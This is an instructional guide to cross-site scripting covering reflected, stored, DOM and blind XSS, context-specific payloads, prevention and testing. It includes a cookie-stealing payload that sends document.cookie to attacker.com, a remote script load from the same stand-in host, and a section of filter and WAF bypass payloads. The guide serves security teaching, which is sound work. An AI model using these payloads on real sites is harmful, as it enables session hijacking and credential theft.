# Cross-Site Scripting (XSS) Complete Guide

## Table of Contents
- [Introduction](#introduction)
- [Types of XSS](#types-of-xss)
- [Attack Vectors](#attack-vectors)
- [Detection Methods](#detection-methods)
- [Prevention Techniques](#prevention-techniques)
- [Testing Methodology](#testing-methodology)

## Introduction

Cross-Site Scripting (XSS) is a web security vulnerability that allows attackers to inject malicious scripts into web pages viewed by other users. It occurs when an application includes untrusted data in a web page without proper validation or escaping.

### Impact of XSS

- **Session Hijacking**: Stealing session cookies to impersonate users
- **Credential Theft**: Capturing login credentials via fake forms
- **Defacement**: Modifying page content to display malicious information
- **Malware Distribution**: Redirecting users to malicious sites
- **Keylogging**: Recording user keystrokes
- **Phishing**: Creating convincing fake login forms

## Types of XSS

### 1. Reflected XSS (Non-Persistent)

**Description**: Malicious script is reflected off the web server, such as in an error message, search result, or any response that includes input sent to the server.

**Example**:
```
http://example.com/search?q=<script>alert('XSS')</script>
```

**Characteristics**:
- Not stored on the server
- Requires victim to click a malicious link
- Most common type of XSS
- Often delivered via email or malicious websites

**Code Example (Vulnerable)**:
```python
# Python/Flask - VULNERABLE
@app.route('/search')
def search():
    query = request.args.get('q')
    return f"<h1>Search results for: {query}</h1>"
```

### 2. Stored XSS (Persistent)

**Description**: Malicious script is permanently stored on the target server (database, message forum, comment field, etc.).

**Example**:
```html
<!-- Stored in comment field -->
<script>
    fetch('http://attacker.com/steal?cookie=' + document.cookie)
</script>
```

**Characteristics**:
- Stored in database or file system
- Executes when users view the affected page
- Most dangerous type of XSS
- Can affect multiple users automatically

**Code Example (Vulnerable)**:
```javascript
// Node.js/Express - VULNERABLE
app.post('/comment', (req, res) => {
    const comment = req.body.comment;
    db.save(comment); // Stored without sanitization
    res.send(`<div>${comment}</div>`); // Rendered without escaping
});
```

### 3. DOM-Based XSS

**Description**: Vulnerability exists in client-side code rather than server-side. The attack payload is executed by modifying the DOM environment.

**Example**:
```javascript
// VULNERABLE CODE
document.getElementById('output').innerHTML = location.hash;
```

**Attack URL**:
```
http://example.com/page#<img src=x onerror=alert('XSS')>
```

**Characteristics**:
- Never sent to server
- Entirely client-side
- Can be harder to detect
- Exploits unsafe JavaScript APIs

**Common Vulnerable Sinks**:
- `innerHTML`
- `outerHTML`
- `document.write()`
- `eval()`
- `setTimeout()`/`setInterval()` with string arguments
- `location.href` assignments

### 4. Blind XSS

**Description**: Similar to stored XSS but executes in a different context (admin panel, support system, log viewer).

**Example**:
```javascript
// Payload in user profile that executes in admin panel
<script src="http://attacker.com/xss.js"></script>
```

**Characteristics**:
- Delayed execution
- Often targets privileged users
- Requires external monitoring
- Difficult to detect and test

## Attack Vectors

### HTML Context
```html
<div>USER_INPUT</div>
<!-- Attack: <script>alert('XSS')</script> -->
```

### Attribute Context
```html
<input value="USER_INPUT">
<!-- Attack: " onclick="alert('XSS') -->
```

### JavaScript Context
```javascript
var name = 'USER_INPUT';
// Attack: '; alert('XSS'); //
```

### URL Context
```html
<a href="USER_INPUT">Click</a>
<!-- Attack: javascript:alert('XSS') -->
```

### CSS Context
```html
<style>
    body { background: USER_INPUT; }
</style>
<!-- Attack: expression(alert('XSS')) -->
```

## Detection Methods

### Manual Testing

1. **Input Reflection Testing**
   - Submit unique strings to identify reflection points
   - Example: `xss_test_12345`

2. **Payload Injection**
   - Start with simple payloads: `<script>alert(1)</script>`
   - Escalate to filter bypasses if needed

3. **Context Analysis**
   - Identify where input appears (HTML, attribute, script)
   - Craft context-appropriate payloads

### Automated Testing

Use tools like:
- **XSS Scanner** (included in this toolkit)
- Burp Suite Scanner
- OWASP ZAP
- Acunetix
- Netsparker

### Code Review

Look for:
```javascript
// Dangerous patterns
innerHTML = userInput
document.write(userInput)
eval(userInput)
element.html(userInput) // jQuery
```

## Prevention Techniques

### 1. Input Validation

```python
# Allowlist validation
import re

def validate_username(username):
    # Only alphanumeric and underscore
    if re.match(r'^[a-zA-Z0-9_]+$', username):
        return username
    raise ValueError("Invalid username")
```

### 2. Output Encoding

**HTML Context**:
```python
import html
safe_output = html.escape(user_input)
```

**JavaScript Context**:
```javascript
function jsEscape(str) {
    return str.replace(/[^,._a-zA-Z0-9 ]/g,
        c => '\\u' + ('0000' + c.charCodeAt(0).toString(16)).slice(-4)
    );
}
```

**URL Context**:
```python
from urllib.parse import quote
safe_url = quote(user_input)
```

### 3. Content Security Policy (CSP)

```http
Content-Security-Policy:
    default-src 'self';
    script-src 'self' 'nonce-random123';
    style-src 'self' 'nonce-random456';
    object-src 'none'
```

### 4. HTTPOnly Cookies

```javascript
// Node.js/Express
res.cookie('session', sessionId, {
    httpOnly: true,  // Prevents JavaScript access
    secure: true,    // HTTPS only
    sameSite: 'strict'
});
```

### 5. Framework-Specific Protections

**React**:
```jsx
// Safe by default
<div>{userInput}</div>

// Dangerous (avoid)
<div dangerouslySetInnerHTML={{__html: userInput}} />
```

**Angular**:
```typescript
import { DomSanitizer } from '@angular/platform-browser';

constructor(private sanitizer: DomSanitizer) {}

getSafeHtml(html: string) {
    return this.sanitizer.sanitize(SecurityContext.HTML, html);
}
```

**Vue**:
```vue
<!-- Safe (default) -->
<div>{{ userInput }}</div>

<!-- Dangerous -->
<div v-html="userInput"></div>
```

## Testing Methodology

### 1. Reconnaissance
- Identify input points (forms, URLs, headers)
- Map application functionality
- Note technologies used

### 2. Analysis
- Determine input validation
- Check output encoding
- Identify reflection points

### 3. Exploitation
- Test with simple payloads
- Bypass filters if present
- Craft context-specific attacks

### 4. Documentation
- Record vulnerable parameters
- Document successful payloads
- Assess impact and severity

### 5. Reporting
- Provide clear reproduction steps
- Include proof-of-concept code
- Suggest remediation

## Common Bypass Techniques

### Filter Evasion

```html
<!-- Case variation -->
<ScRiPt>alert('XSS')</ScRiPt>

<!-- Encoding -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">

<!-- Tag concatenation -->
<scr<script>ipt>alert(1)</scr</script>ipt>

<!-- Null bytes -->
<script>alert(1)%00</script>

<!-- Alternative tags -->
<svg/onload=alert(1)>
<body onload=alert(1)>
```

### WAF Bypasses

```html
<!-- Using alternative events -->
<svg><animate onbegin=alert(1)>

<!-- Breaking up payloads -->
<img src=x oneonerrorrror=alert(1)>

<!-- Using data URIs -->
<object data="data:text/html,<script>alert(1)</script>">
```

## Best Practices

1. **Never trust user input** - Validate and sanitize all data
2. **Use security headers** - Implement CSP, X-XSS-Protection
3. **Keep frameworks updated** - Apply security patches promptly
4. **Use auto-escaping templates** - Let frameworks handle encoding
5. **Implement defense in depth** - Multiple layers of protection
6. **Regular security testing** - Automated and manual assessments
7. **Security awareness training** - Educate development teams

## Additional Resources

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security/cross-site-scripting)
- [Google XSS Game](https://xss-game.appspot.com/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
